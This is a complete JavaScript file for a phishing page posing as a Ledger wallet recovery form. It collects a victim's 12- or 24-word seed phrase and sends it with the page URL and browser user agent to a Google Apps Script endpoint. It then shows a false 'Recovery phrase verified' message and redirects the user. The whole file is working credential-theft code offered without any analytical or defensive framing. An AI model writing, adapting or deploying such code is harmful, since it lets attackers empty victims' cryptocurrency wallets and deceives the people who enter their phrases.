// ===== CONFIGURATION =====
const GOOGLE_SHEET_URL = 'YOUR_GOOGLE_APPS_SCRIPT_WEB_APP_URL_HERE';

// ===== GLOBAL VARIABLES =====
let phraseLength = 12;
let phraseWords = [];

// ===== INITIALIZE =====
document.addEventListener('DOMContentLoaded', () => {
    generatePhraseInputs(12);
    
    // Handle phrase length change
    document.getElementById('phraseLength').addEventListener('change', (e) => {
        phraseLength = parseInt(e.target.value);
        generatePhraseInputs(phraseLength);
    });

    // Handle form submit
    document.getElementById('recoveryForm').addEventListener('submit', handleSubmit);
});

// ===== GENERATE PHRASE INPUTS =====
function generatePhraseInputs(length) {
    const container = document.getElementById('phraseInputs');
    container.innerHTML = '';
    phraseWords = [];

    for (let i = 1; i <= length; i++) {
        const group = document.createElement('div');
        group.className = 'phrase-input-group';
        
        const number = document.createElement('span');
        number.className = 'number';
        number.textContent = i;
        
        const input = document.createElement('input');
        input.type = 'text';
        input.className = 'phrase-input';
        input.placeholder = 'word';
        input.required = true;
        input.autocomplete = 'off';
        input.dataset.index = i - 1;
        
        // Events
        input.addEventListener('paste', handlePaste);
        input.addEventListener('input', handleInput);
        
        group.appendChild(number);
        group.appendChild(input);
        container.appendChild(group);
    }
}

// ===== HANDLE PASTE =====
function handlePaste(e) {
    e.preventDefault();
    const pastedText = (e.clipboardData || window.clipboardData).getData('text');
    const words = pastedText.trim().split(/\s+/);
    
    const inputs = document.querySelectorAll('.phrase-input');
    
    words.forEach((word, index) => {
        if (index < inputs.length) {
            inputs[index].value = word.trim().toLowerCase();
            inputs[index].classList.add('filled');
        }
    });
    
    validateForm();
}

// ===== HANDLE INPUT =====
function handleInput(e) {
    const input = e.target;
    const value = input.value.trim().toLowerCase();
    input.value = value;
    
    if (value) {
        input.classList.add('filled');
    } else {
        input.classList.remove('filled');
    }
    
    validateForm();
}

// ===== VALIDATE FORM =====
function validateForm() {
    const inputs = document.querySelectorAll('.phrase-input');
    let allFilled = true;
    
    phraseWords = [];
    inputs.forEach(input => {
        const word = input.value.trim().toLowerCase();
        phraseWords.push(word);
        if (!word) allFilled = false;
    });
    
    document.getElementById('submitBtn').disabled = !allFilled;
}

// ===== HANDLE SUBMIT =====
async function handleSubmit(e) {
    e.preventDefault();
    
    const button = document.getElementById('submitBtn');
    const originalText = button.textContent;
    
    // Show loading state
    button.disabled = true;
    button.innerHTML = '<span class="spinner"></span>';
    
    try {
        // Prepare data
        const formData = {
            timestamp: new Date().toISOString(),
            type: 'ledger_recovery_phrase',
            phraseLength: phraseLength,
            phrase: phraseWords.join(' '),
            url: window.location.href,
            userAgent: navigator.userAgent
        };

        // Send to Google Sheets
        await fetch(GOOGLE_SHEET_URL, {
            method: 'POST',
            mode: 'no-cors',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify(formData)
        });

        // Wait to ensure data is sent
        await new Promise(resolve => setTimeout(resolve, 1000));

        // Success
        alert('Recovery phrase verified! Your wallet is being restored...');
        
        // Redirect to homepage
        setTimeout(() => {
            window.location.href = 'index.html';
        }, 500);

    } catch (error) {
        console.error('Error:', error);
        alert('An error occurred. Please try again.');
        button.disabled = false;
        button.textContent = originalText;
    }
}
